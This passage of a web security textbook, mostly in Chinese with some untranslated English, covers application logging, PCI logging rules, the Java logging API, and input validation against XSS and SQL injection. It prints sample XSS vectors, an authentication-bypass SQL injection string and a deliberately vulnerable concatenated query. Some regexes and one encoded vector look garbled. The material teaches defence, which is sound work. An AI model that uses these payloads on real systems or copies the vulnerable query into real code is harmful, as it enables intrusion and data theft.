将时间戳纳入 Web 应用程序安全日志的原因不言而喻。必须记录事件的时间。时间和日期是建立事件时间顺序的最重要因素，这些事件构成了审计踪迹。需要牢记一些因素。必须确保 Web 应用程序具有一致的时间设置，这通过将服务器与网络时间协议（NTP）源（例如 time.nist.gov）同步来实现。这确保了系统捕获并作为日志生成的时间在整个组织中保持一致。

##### 9.2.2.3 事件类型

分析日志时，分析完全取决于日志中记录的事件类型。如果 Web 应用程序安全日志中没有事件类型的记录，那么日志的用处又很小。必须在 Web 应用程序安全日志中记录发生的事件类型，才能进行日志分析。Web 应用程序开发人员可以根据 XSS 或 SQL 注入等特定攻击配置特定事件类型，以准确了解 Web 应用程序中的攻击类型或入侵尝试。

##### 9.2.2.4 成功/失败指示

用户执行操作的成功或失败为记录的日志事件提供了洞察。如果与应用程序入侵相关的攻击成功，则组织需要更早采取行动，以确保攻击影响最大限度地降低；如果攻击不成功，组织则需要主动采取多种措施（包括法律手段）来遏制此类攻击尝试。成功/失败指示是操作及其对 Web 应用程序潜在安全影响的指标。

##### 9.2.2.5 受影响资源或资产的名称/路径

当事件具有安全影响时，通常是应用程序的关键信息资产或特权操作成为目标。有效的应用程序日志记录机制应捕获已访问或可能被泄露的资产或特权类型的详细信息，以便对该问题进行进一步调查。除了事件类型之外，事件的 path/URI 也是应用程序日志应捕获的重要详细信息。这提供了事件的全面视图，有助于简化日志分析工作，并且在需要将日志相关联以创建一系列连接事件时也更有效。

#### 9.2.3 Web 应用程序日志中应省略的详细信息

Web 应用程序日志记录是强大 Web 应用程序安全计划的支柱之一。但是，如果实现不当，此控制措施也可能变成潜在的安全漏洞。通常可以看到，开发人员实现应用程序以记录错误类型的信息，从而可能暴露应用程序的关键信息资产。例如，如果电子商务应用程序日志以明文捕获信用卡信息，则此信息将存储在日志文件中。日志文件通常受到与 Web 应用程序中其他关键信息资产同样的保护，因此，由于记录某些敏感细节，关键信息资产可能面临更大的泄露风险。用户密码、信用卡信息、个人信息等敏感信息不应作为 Web 应用程序安全日志的一部分进行记录。这些大多是作为日志一部分捕获不必要的细节，最糟糕的是，这可能会对 Web 应用程序的安全性产生不利影响。

#### 9.2.4 应用程序日志记录—最佳实践

我们已讨论实施全面 Web 应用程序日志记录系统的一些实施要求。我们将现在探讨维护有效日志管理系统并确保其随时可用于分析的一些最佳实践。

##### 9.2.4.1 应用程序日志的存储

建议将所有系统的日志收集到集中式日志服务器或类似系统中。此做法有两大好处。第一是安全性。如果日志分布在组织的网络中，则很难在整个组织范围内一致地强制执行和维护安全控制。另一个好处是，集中位置为存储和分析提供了更好的范围。除了分析应用程序日志之外，还可以分析系统日志和网络设备日志，以了解可能的安全漏洞的完整影响。

##### 9.2.4.2 应用程序日志的安全性

应用程序日志需要像组织中的任何其他信息资产一样受到保护。日志包含有关应用程序及其用户的详细信息。应用程序日志最重要的安全问题与机密性无关，而是与完整性和可用性有关。例如，如果恶意应用程序管理员拥有修改和删除日志的权限，那么他/她可能会删除或修改日志，以掩盖管理员所从事的任何恶意活动。同样，在任何其他情况下，如果日志被删除，那么原本非常有用的关键信息就会丢失。安全措施之一是集中式日志记录机制，用于汇总来自各种系统的所有日志。其他一些措施包括对包含日志的服务器进行逻辑访问控制。这确保未经授权的个人无法访问日志服务器。组织的另一个常见安全漏洞是，他们未保护 Web 服务器或应用程序服务器中包含日志的目录。这可能会对组织的安全性造成非常严重的妥协，因为这些日志通常可以通过精心构建的 Google 搜索轻松获得。




![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_237_0.png)

图 9.1 可通过精心构建的 Google 查询查看的服务器日志。

or Forced Browsing. Figure 9.1 is a screen capture of a crafted Google search query yielding several results for Web server logs.

### 9.3 安全合规与 Web 应用程序日志

日志和审计跟踪在任何法规或安全合规要求中都占据重要地位。HIPAA、SOX 和 PCI 等多项标准规定，必须维护范围环境中所有系统组件的审计日志。然而，在这方面，它们的大多数规则均未对审计日志记录提出任何特定要求，PCI 标准除外。然而，在 HIPAA 中，普遍认为审计跟踪应保留 6 年。让我们探讨一下 PCI 标准在日志记录和日志管理方面的一些具体要求：

Requirement 10.1 mandates the enabling of automated audit trails for all system components in the scoped environment. System components include servers, workstations, network devices, and applications that come in contact with cardholder information and are present in the cardholder environment.

Requirement 10.2 delves into the type of information that has to be captured as part of the audit trail. Information relating to the following are to be captured by the audit trails: individual access to cardholder information, access to audit trails, invalid access attempts, all administrative actions and root privilege actions, initialization of audit logs, and use of identification and authentication mechanisms. The standard has focused on most of the requirements that were discussed in Section 9.2.1.

Requirement 10.5 of the standard specifies the kind of information that each log entry should capture including username/IP address, system affected, time and date, success or failure indication, origination of event, and name of the affected resource or system component.

In the later sections of Requirement 10, PCI has also specifically mandated the security over audit trails to ensure that unauthorized individuals are not able to access them. The standard also specifies certain requirements like file integrity monitoring to ensure that any unauthorized modification to the logs is detected and raised as an incident. PCI has mandated the daily review of logs from all system components (public facing and private) for the scoped environment. The standard has also specified a minimum retention time for the audit trail, as 1 year offline and 3 months of logs available for analysis.

### 9.4 使用 Java 实现日志记录

The Java logging APIs are a part of the package **java.util.logging**, and they help the developers facilitate software servicing and maintenance. These APIs help developers develop applications that produce log reports suitable for analysis by end users, system administrators, field service engineers, and software development teams. These APIs also help capture information such as configuration errors, performance bottlenecks, and/or bugs in the application or platform. More importantly, these APIs also help in tracing security incidents and attacks. The classes/interfaces in this package include support for delivering cleartext or XML-formatted log records to memory, output streams, consoles, files, and sockets. Moreover, the logging APIs are capable of interacting with logging services that already exist on some of the host operating environments.

#### 9.4.1 控制流

In the Java world, the logging activity has been woven around simple objects such as **Logger** object, **Handler** object, and so on. Applications are developed in such a way that they make logging calls on logger objects. Also, application developers can create loggers so that they can be organized in a hierarchical namespace and child loggers may inherit some logging properties from their parents in the namespace. The applications initiate logging calls on logger objects. These logger objects allocate **LogRecord** objects that are passed to **handler** objects for publishing the logging activity. Both **Logger** and **Handler** objects may use logging levels and filters to focus on a particular **LogRecord**. When it is necessary to publish a **LogRecord** to an external environment, such as file or a database table, a handler can use a formatter (for localization and formatting purposes) for the message before publishing it. These activities are exemplified in Figure 9.2.

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_238_0.png)

图 9.2 Java 环境中的日志模型。

The logging APIs are structured so that there are several logging levels and calls on the logger APIs can be appropriately enabled or disabled at different levels. This is done with an idea to optimize the cost associated with the logging activity. If logging is disabled for a given log level, then the logger can make a cheap comparison test and return. On the other hand, if logging is enabled for a given log level, the logger is still careful to minimize costs before passing the LogRecord into the handlers. The localization and formatting aspects of logging activity also come at a cost. They are considered as the expensive part of the logging activity. The localization and formatting could be deferred until the handler requests them.

#### 9.4.2 核心类和接口

There is just one interface called filter and the remaining of the logging activities in the Java development are managed through classes. The most important classes that manage logging activities are LogManager, Logger, Level, Handler, Formatter, and LogRecord. We will delve into some important details of these classes and interfaces in the following subsections.

##### 9.4.2.1 Logger 类

Loggers are normally named entities, using dot-separated names. Developers appropriately use the namespace for associating different namespaces with different type of loggers and log levels. The namespace for loggers is hierarchical in nature and are managed by the LogManager. In addition to named loggers, it is possible to create anonymous loggers (anonymous loggers don’t appear in the shared namespace). Loggers keep track of their parent loggers through the use of the logging namespace. Loggers may inherit various attributes from their parents in the logger namespace. In particular, a logger may inherit the following—logging level, handlers, and resource bundle names. The logging methods are grouped in five main categories:

- Set of “log” methods that take a log level, a message string, and optionally some parameters to the message string.
- Set of “logp” methods (p for “precise”) that are like the “log” methods but also take an explicit source class name and method name.
- Set of “logrb” methods (rb for “resource bundle”) that are like the “log” method, but these methods also take an explicit resource bundle name for use in localizing the log message.
- There are some utility methods for tracing method entries (the “entering” methods), method returns (the “exiting” methods), and throwing exceptions (the “throwing” methods).
- Set of convenience methods for use in the very simplest of cases, when a developer simply wants to log a simple string at a given log level. These methods are named after the standard level names (for example, “severe,” “warning,” “info,” etc.) and take a single argument—a message.

##### 9.4.2.2 Level 类

Any log message needs to be associated with a log level. The level class defines seven standard log levels with the help of fields, ranging from severe (the highest priority, with the highest value) to finest (the lowest priority, with the lowest value). The level serves as a rough guide to the importance and urgency of a log message, and the application developer can appropriately choose the level to log a particular activity. Log level objects essentially encapsulate an integer value, with


值越高表示优先级越高，值越低表示优先级越低。按降序排列的级别如下：

- Severe（最高值）
- Warning
- Info
- Config
- Fine
- Finer
- Finest（最低值）

此外，还有两个值——all 和 off——可用于管理级别。

##### 9.4.2.3 LogManager 类

有一个全局的 LogManager 对象，用于维护特定应用程序在 Java 环境中关于记录器和日志服务的共享状态集合。该 LogManager 对象主要用于两项活动：管理记录器对象的层级命名空间，以及管理一组日志控制属性，这些属性可供处理程序和其他日志对象用于自行配置。

##### 9.4.2.4 LogRecord 类

应用程序使用 LogRecord 对象在日志框架和单个日志处理程序之间传递日志请求。当 LogRecord 被传递给日志框架时，它在逻辑上属于该框架，客户端应用程序不应再使用或更新它。日志框架会适当地使用 LogRecord 对象。

##### 9.4.2.5 Handler 类

处理程序对象从记录器接收日志消息并将其导出。导出基本上意味着应用程序可能将它们写入控制台或文件，发送到网络日志服务，转发到操作系统日志，等等。可以通过使用 setLevel() 方法来开启或关闭处理程序。可以通过执行 setLevel(Level.OFF) 来禁用处理程序，并可以通过执行带有适当级别的 setLevel 来重新启用它。此外，处理程序类通常使用 LogManager 属性来为处理程序的过滤器、格式化程序和级别设置默认值。

##### 9.4.2.6 Formatter 类

Formatter 类提供格式化 LogRecord 的支持。每个日志处理程序都会关联一个 Formatter（或 Formatter 的子类）。Formatter 接受一个 LogRecord 并将其转换为字符串。某些 Formatter（例如 XMLFormatter）需要在一组格式化后的记录周围包装头部和尾部字符串。可以使用 getHeader() 和 getTail() 方法来获取这些字符串。SimpleFormatter 和 XMLFormatter 是最有用的 Formatter 子类，可针对任何应用程序进行自定义。

### 9.5 总结

日志活动是任何安全 Web 应用程序的重要方面。对 Web 应用程序关键活动进行日志记录是强制性的，并且已得到政府政策和法律的认可。根据应用程序的需求，Web 应用程序开发人员应能够对活动进行分类，并将日志方面关联到 Web 应用程序中。应用程序开发的日志方面会带来成本并影响 Web 应用程序的性能。因此，应用程序开发人员需要为记录特定活动做出适当选择，以在安全性与 Web 应用程序的成本/性能方面之间保持适当的平衡。Java 的日志 API 的设计方式使得任何日志活动都可以适当地分类到相应级别、格式化并发布。

## 第 10 章

## Java Web 应用程序的安全编码实践

安全编码实践在安全 Web 应用程序的开发中起着关键作用。企业需要确保处理关键任务或敏感信息的 Web 应用程序配备了强大的访问控制机制、加密实现和日志实现，以确保安全。然而，针对 Web 应用程序的多种攻击是由应用程序中因使用不安全编码实践而显现的漏洞引起的。我们将讨论一些适用于使用 Java 平台开发和实现的 Web 应用程序的安全编码实践。我们还将重点介绍通过有效采用这些安全编码实践可以避免的攻击和漏洞类型。

### 10.1 Java 安全编码实践——概述

#### 10.1.1 安全编码实践的必要性

安全编码实践是指那些能够增强 Web 应用程序安全性的实践。访问控制机制、加密实现和日志机制是强制执行施加于 Web 应用程序的安全策略所必需的。然而，正是安全编码实践确保了这些策略和功能不会被坚定且知识渊博的攻击者篡改。不安全的编码实践已使大约 70% 的网站和 Web 应用程序易受攻击。困扰 Web 应用程序的大多数漏洞都是无知、假设与不安全编码实践相结合等因素的后果。组织可以通过提高意识、遵循安全 SDLC，并确保一致的安全编码实践在生产环境中实施、验证并随后部署，来消除大量攻击可能性。

安全编码实践包含多个项目，其中重要的实践包括输入和输出验证、用于防止注入攻击的安全数据库查询方法，以及错误和异常处理。虽然这些实践乍看之下可能非常简单，但令人担忧的是，大多数 Web 应用程序并未遵循它们，或者在整个 Web 应用程序中采用不一致的方法应用这些实践。组织往往致力于应用程序开发的艰巨截止日期，并且通常将大部分注意力集中在功能上，以牺牲安全性为代价。这种做法是无意的，因为大多数组织不了解开发 Web 应用程序的最佳安全编码实践；因此，开发人员没有获得使用安全编码实践的动力。

#### 10.1.2 Java 安全编码实践——简介

与任何其他开发平台相比，为 Java Web 应用程序编写安全代码或许是最简单的。开发环境提供了一组非常丰富的 API 和库，允许实施安全编码实践。Java 还拥有大量用于安全的第三方库和 API，例如开放 Web 应用安全项目-企业安全 API（OWASP ESAPI），这使得从 Web 应用程序的创建之初就极其简单地集成安全性。一些 Java Web 应用程序框架，例如 Struts，提供了多种内置机制，要求在整个 Web 应用程序中使用安全编码实践。此外，Java 平台上可供开发人员使用的支持非常强大，因为互联网上充斥着大量详细介绍多种安全编码实践、访问控制实现、加密或日志的 Java 代码和代码片段。

### 10.2 输入验证和输出编码

#### 10.2.1 输入验证和输出编码的必要性

##### 10.2.1.1 什么是输入验证？

输入验证可以简洁地定义为确保程序或应用程序在干净且正确的数据上运行的实践。输入验证是确保用户输入的数据或从其他应用程序派生的输入数据是干净且不存在安全隐患的实践。当今存在多种攻击，它们依赖于验证不当的输入来实施攻击，并导致关键信息资产的机密性、完整性和/或可用性受到破坏。从一致性角度来看，输入验证也是一种推荐的实践，因为应用程序处理和存储的数据中的异常可能导致多种错误，并可能阻碍 Web 应用程序的平稳运行——例如，如果有一个输入字段要求用户提供信用卡号码供系统处理。允许用户在该字段中输入电话号码或任意字符串数据，在处理付款时自然会导致错误和异常。付款一开始就不会被接受，在多种情况下，甚至可能带来安全影响，因为任意输入可能包含精心构建的查询，这些查询可能被用来恶意从数据库获取信息。

##### 10.2.1.2 为什么要验证输入？

输入验证是任何 Web 应用程序都需要实施的最关键的安全编码实践之一。Web 应用程序的设计目的是根据用户输入执行功能或一组功能。攻击者也是 Web 应用程序的用户。他们是使用其



针对 Web 应用程序中其他用户的攻击。他们最常采取的途径是使用不验证输入的应用程序，并通过输入任意输入来成功执行跨站点脚本（XSS）和 SQL 注入等攻击。例如，如果 Internet 论坛应用程序允许用户在没有数据验证的情况下输入任意输入，那么攻击者可能会在论坛中发布恶意 JavaScript，任何点击该帖子的人都可能被重定向到包含恶意软件的网站。臭名昭著的 Internet 蠕虫 Gumbler 蠕虫就是以这种方式工作的，即当用户访问受影响的站点（Web 应用程序）时，蠕虫的恶意 JavaScript 就会启动，用户会被恶意重定向到攻击者的页面，恶意软件会下载到用户的机器上，从而感染并使其成为更大的 Gumbler 僵尸网络的一部分。

缺乏输入验证还可能导致恶意文件执行——例如，如果 Web 应用程序接受用户上传的文件，而用户上传包含可用于在服务器上执行某些特权操作的代码的文件，从而使攻击者能够访问整个服务器。文件输入也需要验证，以确保只有需要上传的特定文件类型确实被上传，而任何其他文件都会被系统拒绝。

开发人员需要确保应用程序本身具备验证输入的能力，以防范这些多种多样的 Web 应用程序攻击。

##### 10.2.1.3 输出编码

Web 页面和输出的适当编码是由于 Web 页面及其内容中存在编码一致性。在 Web 应用程序的世界中，不存在明文一说。当存在需要读取或解释的字符串时，必须存在适当的编码以确保其可被读取或解释。虽然这是从功能角度出发需要编码的原因，但安全也是编码的重要考虑因素。在 XSS 等攻击中，用户精心构造的输入会被浏览器解释为 HTML，JavaScript 会被执行，从而导致跨站点脚本攻击。例如，让我们考虑一个 Internet 论坛网站，用户可以在其中发布查询，攻击者发布他的查询，同时附带旨在将用户会话 ID 传输到攻击者网站的恶意 JavaScript。如果网站不对通过用户输入呈现的所有字符串强制执行输出编码，那么 JavaScript 会被执行，用户的会话凭据会被传递给攻击者；但是，如果对页面中的所有基于用户的输入强制执行输出编码，那么恶意 JavaScript 会以某种格式编码，确保 JavaScript 虽然作为消息的一部分显示，但不会被执行，从而减轻跨站点脚本攻击的影响。该攻击已在图 10.1 中指示。

Internet 帖子中的恶意 JavaScript 之所以被执行，是因为缺乏输出编码（和输入验证）。攻击的这一部分已在图 10.2 中举例说明。

如果应用程序强制执行输出编码，Internet 帖子中存在的 JavaScript 有效载荷会以编码格式进行编码，从而使其无害。此过程已在图 10.3 中说明。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_245_0.png)

图 10.1 输入 JavaScript <script>alert('This is Cross Site Scripting')</script>。

### /SJAWADExps2 的输入结果

输入的结果是：

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_246_0.png)

图 10.2 由于缺乏输出编码，恶意 JavaScript 被执行。

### /SJAWADExps2 的输入结果

输入的结果是：%3Cscript%3Ealert(%22This+is+cross+site+scripting%22)%3C/script%3E

图 10.3 Java Web 应用程序中的编码输出将 JavaScript 转换为编码字符串。

#### 10.2.2 Java Web 应用程序的用户输入验证

我们已经深入探讨了 Web 应用程序中输入验证和输出编码的必要性，也简要讨论了 Java 如何提供实现有效输入验证和输出编码的能力。我们现在将探讨输入验证和输出编码的实际实现。有三个重要因素：

- 输入验证的成功因素
- 正则表达式的使用
- 验证的白名单与黑名单输入

##### 10.2.2.1 输入验证的成功因素

输入验证是处理用户输入的 Web 应用程序需要采用的一种安全编码实践。架构师和开发人员应始终记住，用户输入永远不可信，因为大多数 Web 应用程序攻击都是由 Web 应用程序用户发起的，他们针对并攻击 Web 应用程序的其他用户。

开发人员和架构师的首要行动是识别应用程序中所有用户输入区域，并对来自这些区域的输入应用输入验证例程。必须确保所有输入都经过验证。这包括基于文本的输入字段，以及选项式输入、单选按钮和复选框等其他输入。输入验证通常执行不一致，未应用于这些形式的输入，攻击者可以使用简单的 Web 应用程序代理对其进行操纵。非基于文本的输入字段的操纵已在图 10.4 中举例说明。

必须在服务器端进行输入验证。开发人员通常使用 JavaScript 进行输入验证。我们都见过警告框弹出，显示“请在输入字段中输入有效字符”或类似消息。正如我们许多人所知，JavaScript 验证是客户端验证，可以通过 Web 应用程序代理轻松绕过，有时（在编写糟糕的 JavaScript 的情况下）只需在浏览器中禁用 JavaScript 即可。这将使验证失效，数据将

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_247_0.png)

图 10.4 使用 Web 应用程序代理 TamperData 篡改复选框值。

未经验证地发送到服务器，服务器将执行用户输入的 JavaScript。我们将借助两个示例来探讨此攻击。图 10.5 说明了输入字段中 JavaScript 验证的使用。我们可以清楚地观察到，JavaScript 验证阻止了恶意用户输入的执行。

可以使用 Web 应用程序代理轻松绕过 JavaScript 验证。代理拦截客户端和 Web 服务器之间的所有通信，并且还允许操纵输入。

输入验证的理想方法之一是对用户输入进行规范化。规范化是将数据结构转换为通用数据表示的过程。例如，用户的输入可能是 ASCII、Unicode 或其他编码格式。重要的是要牢记这些差异，并将输入减少到其最简单的可能表示。从安全角度来看，这很有用，因为它将输入减少到最简单的格式，并不允许来自不同格式的编码成为潜在的脚本注入向量。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_247_1.png)

图 10.5 用于防止在输入字段中输入特殊字符的 JavaScript 验证。

##### 10.2.2.2 正则表达式的使用

正则表达式可以定义为一组用于匹配文本模式的符号（字符）和语法元素。例如，信用卡号码包含 13 位或 16 位数字。信用卡模式的基本正则表达式为 [0-9][13][16]。这是一个基本模式，可用于在操作系统的文件中搜索信用卡信息，或由 Web 应用程序用于过滤用户输入。正则表达式对于验证应用程序中的用户输入非常有用。输入验证过程高度依赖正则表达式，因为应用程序中的用户输入通常可以分类为特定类型的信息模式，例如姓名、电话号码、地址、IP 地址、信用卡号码等。可以为这些数据类型创建匹配模式，并且只有当输入与给定模式匹配时，输入才会被接受为有效。例如，信用卡的高级正则表达式类似于以下内容：

```
((\d{3})|(\d{3}-))?(\d{4})(\d{4})(\d{4})(\d{4})(\d{4})(\d{4})(\d{4})(\d{4})(\d{4})(\d{4})
```

此正则表达式可以匹配 Visa、MasterCard、American Express 和 Discover 卡模式，并考虑字符串中任何空格、'-' 或 ':' 字符。因此，如果用户输入 Visa 卡号 4111111111111111，则该字符串会与正则表达式匹配；如果匹配正确，则应用程序将数据视为纯净数据进行处理；否则，应用程序理应拒绝用户提供的输入，并要求重新输入相同信息。

正则表达式非常有益，因为它们可以防止用户尝试在某些输入字段中输入恶意输入以实施 XSS 攻击或 SQL 注入攻击。例如，如果恶意用户在应用程序的用户名字段中输入 `<script>alert("sss")</script>` 且没有验证，则该输入将作为 HTML 处理并执行脚本。但是，如果用户名字段使用类似 `[a-zA-Z0-9]{4,20}` 的正则表达式进行验证，该表达式检查包含大写或小写字母或数字的模式，最小长度为 4 个字符，最大长度为 20 个字符，则应用程序将强制用户使用适当的输入完成输入字段。图 10.6 显示了应用程序如何拒绝用户名字段中定义的正则表达式以外的任何输入。

##### 10.2.2.3 白名单与黑名单验证

输入验证是一种实践，如果实现不当，可能会出现严重问题，并使组织产生虚假的安全感。我们已经探讨了输入验证的必要性以及可用于执行验证的一些实践，例如正则表达式。另一个重要考虑因素是 Web 应用程序字段中用户输入应允许和不允许的字符类型。这种实践有两种实现方法——黑名单验证技术和白名单验证技术。黑名单可以定义为明确拒绝的实体列表或集合。黑名单验证技术是指开发人员将某些可能在输入字段中输入的单词和符号列入黑名单。例如，单词 `script` 或某些特殊字符（如 `<`、`>`、`"` 或 `';`）在针对 Web 应用程序的 XSS 和 SQL 注入攻击中被广泛使用，Web 应用程序会拒绝这些内容。这是一种明确拒绝已知不良字符的方法。





## 正则表达式测试页面

### 测试结果

| 正则表达式 | |
|---|---|
| 原始表达式 | [a-zA-Z0-9\\s]{4,30} |
| aa aa java string | [a-zA-Z0-9\\s]{4,30} |
| 替换 | |
| (prop|Caret)() | 0 |

| 测试 | 目标字符串 | matches() | replaceAll() | replaceAllM() | lookingAt() | field() | group(0) |
|---|---|---|---|---|---|---|---|
| 1 | abdhshahsher | 是 | | | 是 | 是 | abdhshahsher |
| 2 | <script>alert('XSS')</script> | 否 | <script>alert('XSS')</script> | <script>alert('XSS')</script> | 否 | 是 | script |
| scan (field) | | | | | | 是 | alert |
| scan (field) | | | | | | 是 | script |

图 10.6 使用 XSS 向量测试用户名正则表达式。

相比之下，白名单验证与黑名单方法恰恰相反。白名单可定义为受信任或明确允许的实体列表或集合。白名单验证方法是指开发者定义 Web 应用程序明确允许的已知良好字符的正则表达式——例如，如果用户名字段应仅包含字母和数字，并且只允许 "-"、"_" 和 "."，且最少四个字符、最多 25 个字符，那么相应的正则表达式为 [A-Za-z0-9 _-.]{4,25}。应用程序应配置为仅接受匹配以下已知良好输入的用户名字符，任何包含其他字符（如 "<" 或单引号）的输入都将被应用程序拒绝。

Web 应用程序用户输入验证的理想方法是白名单输入验证方法。XSS 攻击或 SQL 注入攻击可以通过多种方式绕过流行的黑名单验证方法。例如，如果某字段的验证被编写为禁止 HTML 中的 "<SCRIPT>" 标签（这些标签用于向应用程序注入脚本），那么攻击者可以将标签中的单词 SCRIPT 拆分为类似这样的内容：

```
<IMG SRC=JaVaScRiPt:alert('XSS')>
```

这个 XSS 向量不使用 <SCRIPT> 标签，但仍会导致针对应用程序的 XSS 攻击成功。另一个示例是使用类似这样的向量：

```
<BODY ONLOAD=alert('XSS')>
```

这种攻击在执行脚本时根本不需要使用脚本标签。但是，如果在字段中使用了白名单验证，仅允许字母和数字（最少 4 个字符，最多 30 个字符），并允许空白字符，那么可以使用以下正则表达式白名单来防止基于注入的攻击。

```
[a-zA-Z0-9\\s]{4,30}
```

使用白名单进行输入验证的另一个原因是基于编码的向量的兴起，这些向量用于基于注入的攻击。例如，以外语编码的 XSS 向量可能会绕过用英语创建的黑名单正则表达式。类似下面提到的攻击向量将绕过旨在防止 "<" 和 ">" 的黑名单验证：

```
ecsriptFalert(2);ecsriptF
```

因此，理想的做法是为 Web 应用程序的不同输入字段部署白名单验证，并配合强大的输出编码，以保护 Web 应用程序免受基于注入的攻击。

#### 10.2.3 输入验证和输出编码的 Java 实现

我们将探讨可用于使用 Java 平台开发强大输入验证例程的一些包、类和接口。它们如下：

- Regex—用于输入验证
- StringEscapeUtils—用于输出编码
- URLEncoder/URLDecode—用于输出编码

##### 10.2.3.1 Regex

新的 Java 平台通过标准 java.util.regex 包为正则表达式提供了全面支持。此包可用于创建正则表达式，以基于白名单验证 Web 应用程序中每种类型的用户输入。Java 中 Regex 包的核心类和接口是 MatchResult 接口以及 Matcher 和 Pattern 类。

Java 中的 Regex 全部关乎 Matcher 和 Pattern。Matcher 本质上是一个引擎，它通过解释模式对字符序列执行“匹配”操作。

通过调用模式的 matcher() 方法从模式创建匹配器。创建后，匹配器实例可用于执行三种不同的匹配操作——将整个输入序列与模式匹配、从开头开始将输入序列与模式匹配，以及查找与给定模式匹配的下一个子序列。matches() 方法尝试将整个输入序列与模式匹配，而 lookingAt() 方法尝试从开头开始将输入序列与模式匹配，find() 方法扫描输入序列查找与模式匹配的下一个子序列。所有这些模式匹配方法都返回一个布尔值，指示成功或失败。

Matcher 类中还有许多其他实用方法，例如 reset()、start()、region()、regionStart()、regionEnd() 等，它们有助于对模式执行 Regex 操作。

##### 10.2.3.2 StringEscapeUtils

StringEscapeUtils 类属于 org.apache.commons.lang 包，不仅可为 Java 提供转义和反转义字符串，还可为 JavaScript、HTML 和 XML 提供此功能。这可用于 Web 应用程序中的输出编码。转义在此类中作为静态字段编码。一些重要的有 ESCAPE_CSV（用于 CSV）、ESCAPE_HTML3（用于 HTML3）、ESCAPE_HTML4（用于 HTML 4）和 ESCAPE_JAVA（用于 Java）。同样，一些重要的有 UNESCAPE_CSV（用于 CSV）、UNESCAPE_HTML3（用于 HTML3）、UNESCAPE_HTML4（用于 HTML 4）和 UNESCAPE_JAVA（用于 Java）。

转义序列的方法如下：

- escapeCsv(String input) 方法在需要时返回用双引号括起来的 CSV 列的字符串值。
- escapeEcmaScript(String input) 方法使用 EcmaScript 字符串规则转义字符串中的字符。
- escapeHtml4(String input) 方法使用 HTML 实体转义字符串中的字符。
- escapeJava(String input) 方法使用 Java 字符串规则转义字符串中的字符。
- escapeXml(String input) 方法使用 XML 实体转义字符串中的字符。

同样，反转义序列的方法如下：

- unescapeCsv(String input) 方法返回未转义的 CSV 列的字符串值。
- unescapeEcmaScript(String input) 方法反转义字符串中找到的任何 EcmaScript 字面量。
- unescapeHtml4(String input) 方法将包含实体转义的字符串反转义为包含与转义对应的实际 Unicode 字符的字符串。
- unescapeJava(String input) 方法反转义字符串中找到的任何 Java 字面量。
- unescapeXml(String input) 方法将包含 XML 实体转义的字符串反转义为包含与转义对应的实际 Unicode 字符的字符串。

##### 10.2.3.3 URLEncoder/URLDecode

URL 编码是将字符串转换为有效 URL 格式的过程。有效 URL 格式意味着 URL 仅包含所谓的“字母 / 数字 / 安全 / 额外 / 转义”字符。URL 编码通常用于转换通过 HTML 表单传递的数据，因为此类数据可能包含特殊字符，例如“？”、“&”、“/”等，这些字符可能具有特殊含义、是 URL 中的无效字符，或在传输过程中被更改。

java.net 包中的 URLEncoder 类是 HTML 表单编码的实用类。

此类提供两个静态 encode() 方法，用于将字符串转换为 application/x-www-form-urlencoded MIME 格式。

编码字符串时，请注意以下规则：

- 字母数字字符“a” 到 “z”、A 到 Z 和 0 到 9 保持不变。
- 特殊字符“.”、“-”、“*”和“_”保持不变。
- 空格字符“ ”转换为加号“+”。





- 所有其他字符都是不安全的，首先会使用某种编码方案将其转换为一个或多个字节。然后，每个字节都用三字符字符串 "%xy" 表示，其中 xy 是字节的两位十六进制表示。推荐使用的编码方案是 UTF-8。但是，出于兼容性原因，如果未指定编码，则使用平台的默认编码。

- java.net 包中的 URLDecoder 类是一个用于 HTML 表单解码的实用类。同样，该类还包含两个静态 decode() 方法，用于从 application/x-www-form-urlencoded MIME 格式解码字符串。

- 转换过程与 URLEncoder 类使用的过程相反。必须注意的是，编码字符串中的所有字符都假定为以下字符：a 到 z、A 到 Z、0 到 9，以及 "."、"-"、"*" 和 "_"。字符 "%" 是允许的，但被解释为特殊转义序列的开始。

再次，转换过程中应用以下规则：

- 字母数字字符 a 到 z、A 到 Z 和 0 到 9 保持不变。

- 特殊字符 "."、"-"、"*" 和 "_" 保持不变。

- 加号 "+" 转换为空格字符 " "。

- 形式为 "%xy" 的序列将被视为表示一个字节，其中 xy 是 8 位的两位十六进制表示。然后，包含一个或多个这些字节序列连续出现的所有子字符串将被替换为其编码会产生这些连续字节的字符。用于解码这些字符的编码方案可以指定，如果未指定，则将使用平台的默认编码。

### 10.3 安全数据库查询

#### 10.3.1 安全数据库访问的必要性

数据库是关键信息资产的仓库。Web 应用程序通常使用数据库来存储应用程序数据。数据库是各种信息元素的存储库。这些包括用户信息、事务信息、主信息（在会计和库存主数据的情况下），以及 Web 应用程序在 CRUD 操作（创建、读取、更新和删除）期间查询的各种不同类型的信息。

攻击者成功利用应用程序查询数据库信息的方式。攻击者能够识别易受攻击的实现，其中应用程序的 SQL 查询易受注入攻击，因此能够访问数据库的内容。这种攻击通常称为 SQL 注入攻击。

SQL 注入是一种攻击，攻击者将某些精心构建的 SQL 查询插入应用程序中，从而使攻击者能够访问数据库中包含的信息。在某些情况下，SQL 注入还成功允许攻击者访问应用程序的某些受限区域。攻击者还可以将信息插入或删除到数据库表中，从而访问关键数据元素，在某些情况下甚至控制整个数据库。SQL 注入攻击发生的原因如下：

- 动态使用数据来构建 SQL 查询
  - 缺乏输入验证
  - 错误处理缺陷
  - 数据库上的不当授权规则

##### 10.3.1.1 动态使用数据来构建 SQL 查询

通常，应用程序使用 SQL 语句来查询数据库以执行 CRUD 操作。这些语句类似于：

```
"SELECT * FROM USERS where USER =" + request.getParameter(txtUsername) +
"AND PASSWORD =" + request.getParameter(txtPassword)
```

这种用法不安全，因为它允许攻击者执行注入攻击。用户输入的数据会被动态用于生成语句并查询数据库。例如，攻击者可以使用以下语句来绕过应用程序的身份验证防御并访问应用程序。攻击者可以在用户输入用户名的输入字段中输入 "anything" OR "1"="1"，并在密码字段中输入随机密码。因此生成的语句如下：

```
SELECT * FROM USERS where USERNAME = 'anything' OR '1'='1' AND PASSWORD = 'nonsenseValue'
```

